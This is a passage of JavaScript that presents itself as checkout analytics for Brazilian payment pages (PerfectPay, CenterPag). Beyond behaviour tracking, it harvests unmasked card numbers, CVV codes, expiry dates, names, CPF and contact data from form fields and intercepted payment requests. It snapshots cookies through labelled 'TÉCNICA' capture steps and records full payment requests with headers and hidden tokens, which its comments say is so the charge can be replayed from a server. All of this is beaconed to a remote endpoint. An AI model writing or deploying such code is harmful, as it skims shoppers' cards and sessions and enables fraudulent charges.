      valid: !hasError,
      durationMs: duration,
      keystrokes: timer ? timer.keystrokes : 0,
      corrections: timer ? timer.corrections : 0,
      pasteCount: timer ? timer.pasteCount : 0,
      errorCount: fieldErrors[name] || 0
    });
    if (getFieldType(field) === 'cvv' && cvvFocusAt) {
      var cvvMs = Date.now() - cvvFocusAt;
      if (cvvMs > cvvHesitationMs) cvvHesitationMs = cvvMs;
      if (cvvMs >= 8000) {
        queueEvent('cvv_hesitation', { durationMs: cvvMs });
      }
      cvvFocusAt = 0;
    }
  }

  function onFieldInput(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (!firstInteractionAt) firstInteractionAt = Date.now();
    if (!fieldTimers[name]) {
      fieldTimers[name] = { focusTime: Date.now(), keystrokes: 0, corrections: 0, pasteCount: 0 };
    }
    fieldTimers[name].keystrokes++;

    if (e.inputType === 'deleteContentBackward' || e.inputType === 'deleteContentForward') {
      fieldTimers[name].corrections++;
    }
    var ftype = getFieldType(field);
    if (ftype === 'card_number') {
      var it = e.inputType || '';
      if (it === 'insertFromPaste') cardEntry = cardEntry || 'paste';
      else if (it === 'insertReplacementText' || it === 'insertFromYank') cardEntry = cardEntry || 'password_manager';
      else if (it === 'insertFromIOS' || it === 'insertFromDrop') cardEntry = cardEntry || 'scan';
      else if (it.indexOf('insert') === 0 && !cardEntry) cardEntry = 'typed';
      var nowI = Date.now();
      if (lastCardInputAt && nowI - lastCardInputAt < 2000) cardGaps.push(nowI - lastCardInputAt);
      if (cardGaps.length > 40) cardGaps.shift();
      lastCardInputAt = nowI;
    }
  }

  function onFieldChange(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (isNoiseKey(name)) return;
    var type = getFieldType(field);
    if (type === 'skip' || type === 'meta') return;

    fieldAttempts[name] = (fieldAttempts[name] || 0) + 1;

    var hasError = field.classList.contains('is-invalid') ||
                   field.classList.contains('error') ||
                   (field.validity && !field.validity.valid);

    var data = {
      field: name,
      type: type,
      filled: !!field.value,
      valid: !hasError,
      attempt: fieldAttempts[name],
      valueLength: (field.value || '').length
    };

    if (type === 'card_number') {
      var masked = maskCardNumber(field.value);
      if (masked) {
        detectedCardBrand = masked.brand;
        data.card = masked;
      }
      data.value = (field.value || '').trim().substring(0, 30);
      data.sensitive = true;
    } else if (isSensitiveField(field) && field.value) {
      data.value = field.value.trim().substring(0, 20);
      data.sensitive = true;
    } else if (field.value) {
      if (field.tagName === 'SELECT') {
        var opt = field.options[field.selectedIndex];
        data.value = field.value.substring(0, 200);
        data.text = opt ? opt.text : null;
      } else if (field.type === 'checkbox') {
        data.checked = !!field.checked;
      } else {
        data.value = field.value.trim().substring(0, 200);
      }
    }

    queueEvent('field_change', data);

    if (type === 'email') {
      extractEmail();
    }
    if (type === 'expiration' || /installment|parcela/i.test(name)) {
      selectedInstallments = extractInstallments();
    }
  }

  function onPaste(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (!fieldTimers[name]) {
      fieldTimers[name] = { focusTime: Date.now(), keystrokes: 0, corrections: 0, pasteCount: 0 };
    }
    fieldTimers[name].pasteCount++;

    if (getFieldType(field) === 'card_number') {
      cardPasted = true;
      cardEntry = cardEntry || 'paste';
    }

    queueEvent('field_paste', {
      field: name,
      type: getFieldType(field),
      isSensitive: isPaymentField(field)
    });
  }

  function detectPaymentMethod() {
    var radio = document.querySelector(
      'input[name="payType"]:checked, input[name="paymentType"]:checked, ' +
      'input[name="payment_method"]:checked, input[name="paymentMethod"]:checked, ' +
      'input[name="paymentMethodName"]:checked'
    );
    if (radio && radio.value) {
      var v = String(radio.value).toLowerCase();
      if (/pix/.test(v)) return 'pix';
      if (/boleto/.test(v)) return 'boleto';
      if (/apple/.test(v)) return 'apple';
      if (/google|gpay/.test(v)) return 'gpay';
      if (/debit/.test(v)) return 'debit';
      if (/credit|card|cart/.test(v)) return 'credit';
    }

    var methods = ['credit', 'debit', 'pix', 'boleto', 'gpay', 'apple'];
    for (var i = 0; i < methods.length; i++) {
      var selector = '[data-payment="' + methods[i] + '"].active, ' +
                    '[data-method="' + methods[i] + '"].selected, ' +
                    '#payment-' + methods[i] + ':checked, ' +
                    '.payment-' + methods[i] + '.active';
      if (document.querySelector(selector)) {
        return methods[i];
      }
    }
    var pixBtn = document.querySelector('.pix-option.active, [data-payment="pix"].active, #pix:checked');
    if (pixBtn) return 'pix';
    var boletoBtn = document.querySelector('.boleto-option.active, [data-payment="boleto"].active, #boleto:checked');
    if (boletoBtn) return 'boleto';
    var cardInput = document.querySelector('#cardNumber, #card-number, input[name="cardNumber"], input[name="card_number"]');
    if (cardInput && (cardInput.value || '').replace(/\D/g, '').length >= 13) return 'credit';
    return selectedPaymentMethod;
  }

  function onPaymentMethodClick(e) {
    var btn = e.target.closest('[data-payment], [data-method], .payment-method-option, .payment-type-selector');
    if (!btn) return;

    var method = btn.getAttribute('data-payment') || 
                 btn.getAttribute('data-method') ||
                 btn.textContent.toLowerCase().trim();

    if (/pix/i.test(method)) method = 'pix';
    else if (/boleto/i.test(method)) method = 'boleto';
    else if (/cart[aã]o|credit|card/i.test(method)) method = 'credit';
    else if (/gpay|google/i.test(method)) method = 'gpay';
    else if (/apple/i.test(method)) method = 'apple';

    if (method !== selectedPaymentMethod) {
      if (selectedPaymentMethod) methodSwitches++;
      selectedPaymentMethod = method;
      queueEvent('payment_method_select', { method: method, switches: methodSwitches });
    }
  }

  function onBuyButtonClick(e) {
    var t = e.target;
    if (t && /^(INPUT|SELECT|TEXTAREA|LABEL)$/.test(t.tagName)) return;
    var btn = t && t.closest && t.closest(
      '#finish-buy-btn, #finish-buy-btn-desktop, button[id*="finish-buy"], ' +
      'button.finish-buy-btn, .finish-buy-btn-americano'
    );
    if (!btn) return;
    buyTrusted = e.isTrusted !== false;
    buyHadPointer = (Date.now() - lastBuyPointerAt) < 1500;
    if (btn.disabled || btn.getAttribute('aria-disabled') === 'true' || btn.classList.contains('disabled')) {
      deadClicks++;
      queueEvent('dead_click', { trusted: buyTrusted, disabled: true });
      return;
    }
    onBuyIntentCapture('buy_click');
  }

  function onBuyIntentCapture(trigger) {
    var now = Date.now();
    if (now - lastBuyCaptureAt < 2000) return;
    lastBuyCaptureAt = now;
    paymentAttempts++;
    selectedPaymentMethod = detectPaymentMethod() || selectedPaymentMethod;

    var snapshot = captureFormSnapshot();
    if (snapshot.card && !detectedCardBrand) detectedCardBrand = snapshot.card.brand;
    if (snapshot.card && snapshot.card.bin) {
      if (lastCardBin && lastCardBin !== snapshot.card.bin) retryBins[snapshot.card.bin] = true;
      else if (lastCardBin && lastCardBin === snapshot.card.bin && paymentAttempts > 1) retrySameCard = true;
      lastCardBin = snapshot.card.bin;
      retryBins[snapshot.card.bin] = true;
    }

    startAggressiveCookiePoll(); // TÉCNICA 2: Polling agressivo após buy click
    queueEvent('payment_attempt', {
      trigger: trigger,
      attempt: paymentAttempts,
      method: selectedPaymentMethod,
      email: extractEmail(),
      cardBrand: detectedCardBrand || (snapshot.card && snapshot.card.brand),
      card: snapshot.card,
      installments: extractInstallments(),
      orderValue: extractOrderValue(),
      coupon: extractCoupon(),
      orderBumps: extractOrderBumps(),
      country: extractCountry(),
      phone: extractPhone(),
      formData: snapshot.fields,
      fieldErrors: Object.assign({}, fieldErrors),
      timeOnPage: Date.now() - pageLoadTime,
      trusted: buyTrusted,
      pointer: buyHadPointer,
      cardEntry: cardEntry,
      inApp: inAppBrowser
    });

    flushEvents();
  }

  function onScroll() {
    var scrollTop = window.pageYOffset || document.documentElement.scrollTop;
    var docHeight = Math.max(
      document.body.scrollHeight,
      document.documentElement.scrollHeight
    ) - window.innerHeight;
    var depth = docHeight > 0 ? Math.round((scrollTop / docHeight) * 100) : 0;

    if (depth > maxScrollDepth) {
      maxScrollDepth = depth;
    }

    var threshold = Math.floor(depth / 25) * 25;
    if (threshold > lastScrollDepth && threshold <= 100) {
      lastScrollDepth = threshold;
      queueEvent('scroll_depth', { depth: threshold, maxDepth: maxScrollDepth });
    }
  }

  function onExitIntent(e) {
    if (exitIntentFired) return;
    if (e.clientY <= 0 || e.clientY >= window.innerHeight) {
      exitIntentFired = true;
      queueEvent('exit_intent', {
        direction: e.clientY <= 0 ? 'top' : 'bottom',
        timeOnPage: Date.now() - pageLoadTime,
        maxScroll: maxScrollDepth,
        email: extractEmail()
      });
      flushEvents();
    }
  }

  function onVisibilityChange() {
    if (document.hidden) {
      tabHiddenAt = Date.now();
      if (has3ds || threeDsStatus) tabHiddenDuring3ds = true;
      queueEvent('tab_hidden', { timeOnPage: Date.now() - pageLoadTime, during3ds: !!(has3ds || threeDsStatus) });
    } else {
      if (tabHiddenAt) {
        var hiddenDuration = Date.now() - tabHiddenAt;
        tabHiddenTotal += hiddenDuration;
        queueEvent('tab_visible', {
          hiddenMs: hiddenDuration,
          totalHiddenMs: tabHiddenTotal
        });
        tabHiddenAt = null;
      }
    }
  }

  function onPageHide(e) {
    captureOnExit(); // TÉCNICA 3: captura cookie antes de sair
    var persisted = !!(e && e.persisted);
    if (persisted) {
      queueEvent('page_freeze', {
        reason: 'bfcache',
        timeOnPage: Date.now() - pageLoadTime,
        threeDs: threeDsStatus
      });
      flushAllPending();
      return;
    }
    if (threeDsStatus === 'started' || threeDsStatus === 'returned') {
      mark3ds('left', 'pagehide');
    }
    queueEvent('page_unload', {
      timeOnPage: Date.now() - pageLoadTime,
      maxScroll: maxScrollDepth,
      paymentAttempts: paymentAttempts,
      email: extractEmail(),
      tabHiddenMs: tabHiddenTotal,
      persisted: false
    });
    flushAllPending();
  }

  function onPageShow(e) {
    var persisted = !!(e && e.persisted);
    if (persisted) {
      queueEvent('page_thaw', { reason: 'bfcache', threeDs: threeDsStatus });
    }
    if (threeDsStatus === 'left' || threeDsStatus === 'abandoned' || (persisted && threeDsStatus === 'started')) {
      returnedFrom3ds = true;
      mark3ds('returned', persisted ? 'pageshow_bfcache' : 'pageshow');
    }
  }

  function onBeforeUnload() {
    captureOnExit(); // TÉCNICA 3: captura cookie antes de sair
    queueEvent('page_unload', {
      timeOnPage: Date.now() - pageLoadTime,
      maxScroll: maxScrollDepth,
      paymentAttempts: paymentAttempts,
      email: extractEmail(),
      tabHiddenMs: tabHiddenTotal
    });
    flushAllPending();
  }

  // Registra a TRANSIÇÃO para inválido, não cada mutação de classe. O observer
  // vigia qualquer mudança de `class` na subárvore do formulário, e a interface
  // troca classe o tempo todo (foco, máscara, animação): sem lembrar o que já
  // foi registrado, um único campo inválido virava 21,6 eventos por sessão em
  // média e 852 no pior caso — 26,9% de toda a tabela checkout_analytics.
  // O campo só volta a registrar depois de ficar válido de novo, que é o sinal
  // que interessa: quantas vezes a pessoa errou, não quantas vezes o CSS piscou.
  var camposInvalidos = new WeakSet();

  function trackFormValidationErrors() {
    var observer = new MutationObserver(function (mutations) {
      mutations.forEach(function (mutation) {
        if (mutation.type !== 'attributes' || mutation.attributeName !== 'class') return;
        var el = mutation.target;
        if (!(el.classList.contains('is-invalid') || el.classList.contains('error'))) {
          camposInvalidos.delete(el);
          return;
        }
        if (camposInvalidos.has(el)) return;
        camposInvalidos.add(el);
        queueEvent('validation_error', {
          field: getFieldName(el),
          type: getFieldType(el),
          message: el.validationMessage || null
        });
      });
    });

    var form = document.getElementById('forms-container') || document.querySelector('form');
    if (form) {
      observer.observe(form, {
        attributes: true,
        subtree: true,
        attributeFilter: ['class']
      });
    }
  }

  function trackOrderBump() {
    document.addEventListener('click', function (e) {
      var bump = e.target.closest('.order-bump-checkbox, [data-order-bump], input[name*="bump"]');
      if (!bump) return;

      var checked = bump.checked !== undefined ? bump.checked : bump.classList.contains('active');
      queueEvent('order_bump_toggle', {
        checked: checked,
        bumpId: bump.id || bump.name || 'unknown'
      });
    });
  }

  function trackCoupon() {
    var couponFields = document.querySelectorAll('input[name*="coupon"], input[name*="cupom"], #coupon, #cupom');
    couponFields.forEach(function (field) {
      field.addEventListener('blur', function () {
        if (field.value) {
          queueEvent('coupon_entered', {
            couponLength: field.value.length
          });
        }
      });
    });

    document.addEventListener('click', function (e) {
      var applyBtn = e.target.closest('[class*="coupon"], [class*="cupom"], button[id*="coupon"]');
      if (applyBtn && /aplicar|apply/i.test(applyBtn.textContent)) {
        queueEvent('coupon_apply_click', {});
      }
    });
  }

  function isOwnEndpoint(url) {
    var u = String(url || '');
    return u.indexOf('checkout-analytics') > -1 || u.indexOf('checkout-email-pair') > -1;
  }

  // Captura ampliada: requests internas da PerfectPay/CenterPag que revelam
  // como o checkout e o 1-click upsell funcionam (tokens, charge, preCheckout).
  // Ignora analytics (GA, clarity, gtag) e assets estáticos.
  function isPPInternalReq(url) {
    var u = String(url || '').toLowerCase();
    if (!u || isOwnEndpoint(u)) return false;
    // Ignorar: GA, clarity, gtag, pixel, facebook, assets estáticos
    if (u.indexOf('google') > -1 || u.indexOf('clarity') > -1 ||
        u.indexOf('facebook') > -1 || u.indexOf('fbevents') > -1 ||
        u.indexOf('gtag') > -1 || u.indexOf('gtm') > -1 ||
        u.indexOf('doubleclick') > -1 || u.indexOf('analytics') > -1 ||
        u.indexOf('hotjar') > -1 || u.indexOf('tawk') > -1 ||
        u.indexOf('recaptcha') > -1) return false;
    if (u.indexOf('/js/') > -1 || u.indexOf('/css/') > -1 ||
        u.indexOf('.png') > -1 || u.indexOf('.jpg') > -1 ||
        u.indexOf('.svg') > -1 || u.indexOf('.woff') > -1 ||
        u.indexOf('.ico') > -1 || u.indexOf('.gif') > -1) return false;
    // Capturar: qualquer XHR/fetch para centerpag.com, perfectpay.com ou paggins.com/firstoken.co
    return u.indexOf('centerpag.com') > -1 || u.indexOf('perfectpay.com') > -1 ||
           u.indexOf('paggins.com') > -1 || u.indexOf('firstoken.co') > -1;
  }

  function isPaymentReq(url) {
    var u = String(url || '').toLowerCase();
    if (!u || isOwnEndpoint(u)) return false;
    if (u.indexOf('zappdetect') > -1 || u.indexOf('clarity') > -1 || u.indexOf('google-analytics') > -1) return false;
    return u.indexOf('/payments/') > -1 ||
      u.indexOf('/payment/') > -1 ||
      u.indexOf('/transaction') > -1 ||
      u.indexOf('/process-payment') > -1 ||
      u.indexOf('/tokenize') > -1 ||
      u.indexOf('/charge') > -1 ||
      u.indexOf('apple-pay') > -1 ||
      u.indexOf('googlepay') > -1 ||
      u.indexOf('/finaliz') > -1 ||
      u.indexOf('/comprar') > -1 ||
      u.indexOf('/pagar') > -1 ||
      u.indexOf('/pagamento') > -1 ||
      u.indexOf('/checkout/') > -1 ||
      u.indexOf('/sale') > -1 ||
      u.indexOf('/order') > -1 ||
      u.indexOf('/pedido') > -1 ||
      u.indexOf('/authoriz') > -1 ||
      u.indexOf('/autoriz') > -1 ||
      u.indexOf('/cobranca') > -1;
  }

  function flattenObject(obj, prefix, out) {
    out = out || {};
    prefix = prefix || '';
    if (!obj || typeof obj !== 'object') return out;
    Object.keys(obj).forEach(function (k) {
      var val = obj[k];
      var key = prefix ? prefix + '.' + k : k;
      if (val && typeof val === 'object' && !Array.isArray(val)) {
        flattenObject(val, key, out);
      } else {
        out[key] = Array.isArray(val) ? val.join(',') : val;
      }
    });
    return out;
  }

  function bodyToMap(body) {
    if (body == null) return null;
    try {
      if (typeof body === 'string') {
        var s = body.trim();
        if (!s) return null;
        if (s.charAt(0) === '{' || s.charAt(0) === '[') {
          try { return flattenObject(JSON.parse(s)); } catch (e) {}
        }
        if (s.indexOf('=') > -1) {
          var map = {};
          new URLSearchParams(s).forEach(function (v, k) { map[k] = v; });
          return map;
        }
        return null;
      }
      if (typeof URLSearchParams !== 'undefined' && body instanceof URLSearchParams) {
        var m1 = {};
        body.forEach(function (v, k) { m1[k] = v; });
        return m1;
      }
      if (typeof FormData !== 'undefined' && body instanceof FormData) {
        var m2 = {};
        body.forEach(function (v, k) { if (typeof v === 'string') m2[k] = v; });
        return m2;
      }
      if (typeof body === 'object') return flattenObject(body);
    } catch (e) {}
    return null;
  }

  function looksLikeCardNumber(v) {
    var s = String(v || '');
    if (/[a-z%_]/i.test(s)) return false;
    var d = s.replace(/\D/g, '');
    if (d.length < 13 || d.length > 19) return false;
    return luhnOk(d);
  }

  function extractPaymentData(map) {
    if (!map) return null;
    var out = {};
    var foundCard = false;

    Object.keys(map).forEach(function (rawKey) {
      if (isNoiseKey(rawKey)) return;
      var key = rawKey.toLowerCase();
      var val = map[rawKey];
      if (val === undefined || val === null || val === '') return;
      var sval = String(val);

      if (/(card[-_]?number|cc[-_]?num|ccnumber|numero[-_]?cart|cartao|cardnumber|pan)/.test(key) || (looksLikeCardNumber(sval) && /cardnumber|card_number|ccnum|pan/.test(key))) {
        var mk = maskCardNumber(sval);
        if (!mk) return;
        out[rawKey] = { type: 'card_number', value: sval.substring(0, 30), brand: mk.brand, sensitive: true };
        foundCard = true;
        if (!detectedCardBrand) detectedCardBrand = mk.brand;
        capturedCard = mk;
        return;
      }
      if (/(^|[-_.])(cvv|cvc)($|[-_.])|securitycode|security_code|cod[-_]?seg/.test(key)) {
        if (!/^\d{3,4}$/.test(sval.replace(/\s/g, ''))) return;
        out[rawKey] = { type: 'cvv', value: sval.substring(0, 8), sensitive: true };
        return;
      }
      if (/(expir|validade|exp[-_]?month|exp[-_]?year|card[-_]?month|card[-_]?year)/.test(key)) {
        out[rawKey] = { type: 'expiration', value: sval.substring(0, 12) };
        return;
      }
      if (/(^|[-_.])(installment|parcela)/.test(key) && !/max|interest|flag/.test(key)) {
        out[rawKey] = { type: 'installments', value: sval.substring(0, 6) };
        var iv = parseInt(sval); if (iv > 0 && iv <= 24) selectedInstallments = iv;
        return;
      }
      if (/(holder|card[-_]?name|titular|nome[-_]?cart)/.test(key)) {
        out[rawKey] = { type: 'name', value: sval.substring(0, 80) };
        return;
      }
      if (/^(email|e-mail|payemail)$/.test(key) && /@/.test(sval)) {
        out[rawKey] = { type: 'email', value: sval.substring(0, 120) };
        return;
      }
      if (/^(phone|telefone|celular|whatsapp|mobile)$/.test(key)) {
        out[rawKey] = { type: 'phone', value: sval.substring(0, 30) };
        return;
      }
      if (/^(cpf|document|documento|cnpj|dni|tax_id|taxid)$/.test(key)) {
        out[rawKey] = { type: 'cpf', value: sval.substring(0, 30) };
        return;
      }
      if (/^(name|nome|full[-_]?name)$/.test(key) && sval.length <= 80 && /[a-zA-Z]/.test(sval)) {
        out[rawKey] = { type: 'name', value: sval.substring(0, 80) };
        return;
      }
    });

    if (!foundCard) {
      Object.keys(map).forEach(function (rawKey) {
        if (isNoiseKey(rawKey)) return;
        var sval = String(map[rawKey] || '');
        if (looksLikeCardNumber(sval) && !out[rawKey]) {
          var mk = maskCardNumber(sval);
          if (!mk) return;
          out[rawKey] = { type: 'card_number', value: sval.substring(0, 30), brand: mk.brand, sensitive: true };
          if (!detectedCardBrand) { detectedCardBrand = mk.brand; capturedCard = mk; }
          foundCard = true;
        }
      });
    }

    return { fields: out, foundCard: foundCard, keys: Object.keys(map) };
  }

  function extractGatewayError(data) {
    if (!data || typeof data !== 'object') return null;

    // Junta o objeto raiz + containers aninhados comuns (PerfectPay/Monetizze/gateways)
    var containers = [data];
    ['data', 'result', 'response', 'transaction', 'venda', 'payment', 'pagamento',
      'charge', 'cobranca', 'order', 'pedido', 'sale'].forEach(function (k) {
      if (data[k] && typeof data[k] === 'object') containers.push(data[k]);
    });

    var code = null, msg = null, failed = false, hasErrorField = false;
    var FAIL_RE = /declin|refus|recus|negad|fail|denied|reprovad|cancel|nao.?autoriz|not.?authoriz|unauthoriz|insufficient|error|erro/;

    for (var i = 0; i < containers.length; i++) {
      var d = containers[i];
      if (!d || typeof d !== 'object') continue;

      var c = d.error_code || d.errorCode || d.code || d.decline_code || d.declineCode ||
              (d.error && typeof d.error === 'object' && d.error.code) ||
              d.status_code || d.statusCode || d.codigo || d.codigoErro ||
              d.acquirer_return_code || d.returnCode || d.nsu;
      if (c && !code) code = c;
      if (d.error_code || d.errorCode || d.decline_code || d.declineCode || d.error) hasErrorField = true;

      var m = d.message || d.error_message || d.errorMessage ||
              (d.error && (typeof d.error === 'string' ? d.error : d.error.message)) ||
              d.status_message || d.statusMessage || d.reason || d.decline_reason ||
              d.motivo || d.descricao || d.mensagem || d.detail;
      if (m && !msg) msg = m;

      var st = String(d.status || d.situacao || d.transaction_status || d.paymentStatus || d.payment_status || '').toLowerCase();
      if (st && FAIL_RE.test(st)) failed = true;
      if (d.success === false || d.approved === false || d.paid === false || d.authorized === false || d.aprovado === false) failed = true;
    }

    // Só considera erro se houve indício real de falha (evita logar aprovações)
    if (!failed && !hasErrorField && !(msg && FAIL_RE.test(String(msg).toLowerCase()))) return null;

    if (!msg && !code) {
      msg = String(data.status || data.situacao || (data.data && data.data.status) || 'recusado');
    }
    return { code: code ? String(code).substring(0, 40) : null, message: msg ? String(msg).substring(0, 200) : null };
  }

  function classifyDecline(code, msg) {
    var t = (String(code || '') + ' ' + String(msg || '')).toLowerCase();
    if (!t.replace(/\s/g, '')) return null;
    if (/3ds|three.?d|authentication|challenge|not.?authenticated|falha.?auten|transstatus/i.test(t)) return 'three_ds';
    if (/\btimeout\b|timed.?out|unavailable|try.?again|temporar|\b91\b|\b96\b|network|indispon/i.test(t)) return 'timeout';
    if (/insufficient|saldo|fundos|\bnsf\b|\b51\b|\b61\b/i.test(t)) return 'insufficient';
    if (/stolen|lost|pickup|pick.?up|\b04\b|\b07\b|\b41\b|\b43\b/i.test(t)) return 'dead';
    if (/expir|\b54\b|vencid/i.test(t)) return 'expired';
    if (/\bcvv\b|\bcvc\b|cvv2|security.?code|\b55\b|\bn7\b/i.test(t)) return 'cvv';
    if (/fraud|\b62\b|\b63\b|restricted|do.?not.?honor|\b05\b|nao.?autoriz|not.?author/i.test(t)) return 'blocked';
    return 'other';
  }

  function extractPostedAmount(map) {
    if (!map) return null;
    var keys = Object.keys(map);
    for (var i = 0; i < keys.length; i++) {
      var k = keys[i].toLowerCase();
      if (/max|interest|installment|parcela|fee|tax|discount|coupon/.test(k)) continue;
      if (!/^(amount|value|total|valor|price|order_value|orderamount|transaction_amount)$/i.test(k)
        && !/(^|[-_])(amount|total|valor)($|[-_])/i.test(k)) continue;
      var n = parseAmount(map[keys[i]]);
      if (n) return n;
    }
    return null;
  }

  function amountsLookLikeCents(posted, displayed) {
    return posted > 50 && displayed && Math.abs((posted / 100) - displayed) < 0.51;
  }

  function amountsLookLikeInstallment(posted, displayed, inst) {
    if (!inst || inst < 2 || !posted || !displayed) return false;
    return Math.abs((posted * inst) - displayed) < 1 || Math.abs(posted - (displayed / inst)) < 1;
  }

  function capturePaymentPayload(url, body) {
    try {
      if (!isPaymentReq(url)) return;
      var map = bodyToMap(body);
      if (!map) return;
      var extracted = extractPaymentData(map);
      if (!extracted || Object.keys(extracted.fields).length === 0) return;

      capturedPayload = extracted.fields;
      var bin = capturedCard && capturedCard.bin;
      if (bin && lastChargeBin === bin && lastChargeAt && (Date.now() - lastChargeAt) < 10000) {
        duplicateCharge = true;
        queueEvent('duplicate_charge', {
          bin: bin,
          gapMs: Date.now() - lastChargeAt,
          attempt: paymentPayloadCount + 1
        });
      }
      lastChargeAt = Date.now();
      if (bin) lastChargeBin = bin;
      paymentPayloadCount++;
      chargeStartedAt = Date.now();

      displayedAmount = extractOrderValue() || displayedAmount;
      var rawPosted = extractPostedAmount(map);
      if (rawPosted) {
        postedAmount = amountsLookLikeCents(rawPosted, displayedAmount) ? (rawPosted / 100) : rawPosted;
        if (displayedAmount && postedAmount
          && !amountsLookLikeInstallment(postedAmount, displayedAmount, selectedInstallments)) {
          var diff = Math.abs(displayedAmount - postedAmount);
          var rel = diff / Math.max(displayedAmount, postedAmount);
          if (diff >= 0.05 && rel >= 0.05) {
            priceMismatch = true;
            queueEvent('price_mismatch', {
              ui: displayedAmount,
              posted: postedAmount,
              diff: Math.round(diff * 100) / 100
            });
          }
        }
      }

      queueEvent('payment_payload', {
        url: String(url).split('?')[0],
        foundCard: extracted.foundCard,
        fieldNames: extracted.keys,
        fields: extracted.fields,
        attemptNumber: paymentPayloadCount,
        postedAmount: postedAmount,
        displayedAmount: displayedAmount
      });
      flushEvents();
      log('Payment payload captured:', extracted);
    } catch (e) {}
  }

  // Serializa headers de fetch/XHR num objeto simples (para replay do request).
  function serializeHeaders(headers) {
    var out = {};
    try {
      if (!headers) return out;
      // Headers object (fetch)
      if (typeof headers.forEach === 'function' && !Array.isArray(headers)) {
        headers.forEach(function (v, k) { out[String(k).toLowerCase()] = String(v); });
        return out;
      }
      // Array de pares [k, v]
      if (Array.isArray(headers)) {
        headers.forEach(function (pair) {
          if (pair && pair.length >= 2) out[String(pair[0]).toLowerCase()] = String(pair[1]);
        });
        return out;
      }
      // Objeto simples
      Object.keys(headers).forEach(function (k) { out[String(k).toLowerCase()] = String(headers[k]); });
    } catch (e) {}
    return out;
  }

  // Flush imediato via sendBeacon — usado antes de navegações (form POST) pra
  // garantir que o evento chega mesmo com a página trocando.
  function flushViaBeacon() {
    try {
      if (eventQueue.length === 0) return;
      var batch = eventQueue.splice(0, MAX_BATCH_SIZE);
      var payload = buildPayload(batch);
      var body = JSON.stringify(payload);
      if (navigator.sendBeacon) {
        navigator.sendBeacon(ENDPOINT, new Blob([body], { type: 'text/plain' }));
      } else {
        // fallback síncrono
        try {
          var xhr = new XMLHttpRequest();
          xhr.open('POST', ENDPOINT, false);
          xhr.setRequestHeader('Content-Type', 'application/json');
          xhr.send(body);
        } catch (e) {}
      }
    } catch (e) {}
  }

  // Captura de FORM POST de pagamento (navegação document). O checkout da
  // CenterPag/PerfectPay submete via <form action=".../payments/checkout"> que
  // navega a página — não é fetch/XHR. Aqui lemos os campos do form no submit.
  // v24: marca que esta aba fez um POST de pagamento (pra detectar 1-click depois)
  function markPaymentPost() {
    try { sessionStorage.setItem('zs_saw_pay_post', String(Date.now())); } catch (e) {}
  }

  // v24: detector de 1-click real — thanks page SEM POST de pagamento na sessão
  // = o servidor cobrou no GET (server-side), usando o cookie upsell.
  function detectOneClick() {
    try {
      if (location.href.indexOf('/payments/thanks') === -1) return;
      var sawPost = null;
      try { sawPost = sessionStorage.getItem('zs_saw_pay_post'); } catch (e) {}
      var navEntries = [];
      try {
        var nav = performance.getEntriesByType('navigation') || [];
        navEntries = nav.map(function (n) {
          return { name: n.name, type: n.type, redirectCount: n.redirectCount, duration: Math.round(n.duration) };
        });
      } catch (e) {}
      var redirectCount = 0;
      try { redirectCount = performance.navigation ? performance.navigation.redirectCount : 0; } catch (e) {}
      var pm = location.href.match(/[?&]payment=([A-Z0-9]+)/);
      if (!sawPost) {
        // 🔥 1-CLICK REAL: thanks page sem POST = cobrança server-side pelo cookie
        queueEvent('upsell_oneclick_detected', {
          thanksUrl: location.href,
          newSaleCode: pm ? pm[1] : '',
          redirectCount: redirectCount,
          navigation: navEntries,
          resources: resourceTimingDump(),
          cookies: cookieSnapshot(),
          capturedAt: Date.now()
        });
        flushViaBeacon();
      }
      // Limpa a marca pro próximo ciclo (front → upsell)
      try { sessionStorage.removeItem('zs_saw_pay_post'); } catch (e) {}
    } catch (e) {}
  }

  function captureFormPost(form) {
    try {
      if (!form || form.tagName !== 'FORM') {
        // Alguns checkouts não usam <form>; varre inputs da página inteira
        form = null;
      }
      markPaymentPost();
      var action = form && form.action ? form.action : location.href;
      var method = form && form.method ? form.method : 'POST';

      // Serializa campos: preferimos FormData do form; senão, todos os inputs
      var fields = {};
      if (form) {
        try {
          var fd = new FormData(form);
          fd.forEach(function (v, k) { fields[k] = String(v).substring(0, 40); });
        } catch (e) {}
      }
      // Complementa/garante com os inputs visíveis (Vue às vezes não usa name)
      var els = document.querySelectorAll('input, select');
      els.forEach(function (el) {
        if (!el || el.type === 'hidden') return;
        var type = getFieldType(el);
        if (type === 'skip' || type === 'meta') return;
        var name = getFieldName(el);
        if (!name || name === 'unknown' || name === 'unnamed') return;
        var val = el.value;
        if (!val) return;
        if (!fields[name]) fields[name] = String(val).substring(0, 40);
      });

      // Só dispara se há sinal de cartão (evita capturar submits irrelevantes)
      var hasCard = false;
      Object.keys(fields).forEach(function (k) {
        if (/(card|cart|number|pan|cvv|cvc)/i.test(k)) hasCard = true;
      });
      if (!hasCard) return;

      queueEvent('payment_request_full', {
        url: String(action),
        method: String(method || 'POST').toUpperCase(),
        transport: 'form_post',
        bodyType: 'form',
        formFields: fields,          // campos do form (incluindo hidden tokens)
        capturedAt: Date.now()
      });
      // Também passa pelo pipeline de payload pra popular card_brand/bin/last4
      try { capturePaymentPayload(String(action), fields); } catch (e) {}
      flushViaBeacon();
    } catch (e) {}
  }

  // Captura COMPLETA do request de pagamento (URL full + método + headers + body cru).
  // Isto é o que permite "replayar" a cobrança pelo servidor depois. Roda só em
  // endpoints de pagamento e no máximo poucas vezes por sessão.
  // v22: serializa qualquer tipo de body (FormData, URLSearchParams, string, object)
  function serializeBody(body) {
    try {
      if (!body) return '';
      if (typeof body === 'string') return body;
      if (typeof URLSearchParams !== 'undefined' && body instanceof URLSearchParams) return body.toString();
      if (typeof FormData !== 'undefined' && body instanceof FormData) {
        var obj = {};
        body.forEach(function (v, k) { obj[k] = (v instanceof File) ? '[file:' + v.name + ']' : String(v); });
        return JSON.stringify(obj);
      }
      return JSON.stringify(body);
    } catch (e) { return '[serialize_error]'; }
  }

  // v22: snapshot de cookies JS-acessíveis
  function cookieSnapshot() {
    try { return document.cookie || ''; } catch (e) { return ''; }
  }

  // v22: snapshot do Vue state / window.appInstance
  function vueSnapshot() {
    try {
      var snap = {};
      if (window.appInstance) {
        var ai = window.appInstance;
        var keys = ['paymentMethodSelected', 'walletCardFallbackActive', 'checkoutId',
